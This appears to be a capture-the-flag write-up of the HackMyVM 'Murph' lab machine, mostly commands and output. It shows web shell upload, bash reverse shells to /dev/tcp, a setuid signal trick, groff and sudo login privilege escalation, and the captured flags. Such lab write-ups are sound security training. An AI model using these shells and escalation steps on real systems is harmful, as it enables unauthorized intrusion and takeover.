---
date: 2025-03-13T23:06:42+08:00
title : 'HackMyVM-Murph'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -p- 192.168.31.182 --min-rate 5000 -o nmapscan/ports
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 08:00:27:95:72:9B (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

$ curl 'http://192.168.31.182'
<!DOCTYPE HTML>
<html>
<body>

<form action="saveit.php" method="get">
Filename: <input type="text" name="filename"><br>
Content: <input type="textarea" name="content"><br>
<input type="submit">
</form>
<!-- I hate php, so php are replaced by wtf-->
</body>
</html>

$ gobuster dir -u http://192.168.31.182 -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -b 403,404 -x php,txt,html,zip,wtf
/index.html           (Status: 200) [Size: 266]
/uploads              (Status: 301) [Size: 169] [--> http://192.168.31.182/uploads/]

$ curl 'http://192.168.31.182/uploads/aaa'
aaa
```

发现上传.php等里面会过滤，并且无法执行

我们构造最终语句

```text
$ curl 'http://192.168.31.182/uploads/a.phtml?cmd=id'
uid=33(www-data) gid=33(www-data) groups=33(www-data)

$ curl 'http://192.168.31.182/uploads/a.phtml?cmd=bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.31.187%2F1234%200%3E%261%22'

$ nc -lnvp 1234
listening on [any] 1234 ...
connect to [192.168.31.187] from (UNKNOWN) [192.168.31.182] 35324
bash: cannot set terminal process group (349): Inappropriate ioctl for device
bash: no job control in this shell
www-data@MiWiFi-RD04-srv:~/html/uploads$

www-data@MiWiFi-RD04-srv:~/html$ ls -la /opt/murph
-rwsr-sr-x 1 root www-data 16896 May 31  2022 /opt/murph


www-data@MiWiFi-RD04-srv:/opt$ ./murph
Waiting SIGUSR1....

www-data@MiWiFi-RD04-srv:~/html/uploads$ pgrep -f murph
13099
www-data@MiWiFi-RD04-srv:~/html/uploads$ kill -10 13099

jen@MiWiFi-RD04-srv:/opt$ id
uid=1000(jen) gid=33(www-data) groups=33(www-data)

jen@MiWiFi-RD04-srv:/home/jen$ cat user.txt
HMVkwXxGPGcaoPNKkH

jen@MiWiFi-RD04-srv:~$ sudo -l
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
Matching Defaults entries for jen on MiWiFi-RD04-srv:
    env_reset, mail_badpass, secure_path=.\:/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User jen may run the following commands on MiWiFi-RD04-srv:
    (pat) NOPASSWD: /usr/bin/groff

jen@MiWiFi-RD04-srv:~$ cat exploit.groff
.sy /bin/sh

jen@MiWiFi-RD04-srv:~$ sudo -u pat groff exp.groff
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
troff: exploit.groff:1: .sy request not allowed in safer mode

jen@MiWiFi-RD04-srv:~$ sudo -u pat groff -U exp.groff
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
bash -c "bash -i >& /dev/tcp/192.168.31.187/1234 0>&1"

$ nc -lnvp 1234
pat@MiWiFi-RD04-srv:~$ sudo -l
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
Matching Defaults entries for pat on MiWiFi-RD04-srv:
    env_reset, mail_badpass, secure_path=.\:/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User pat may run the following commands on MiWiFi-RD04-srv:
    (root) NOPASSWD: /usr/bin/login

pat@MiWiFi-RD04-srv:~$ sudo /usr/bin/login -f root

root@MiWiFi-RD04-srv:~# cat root.txt
HMVRzKuifxeTnsjOpt
```
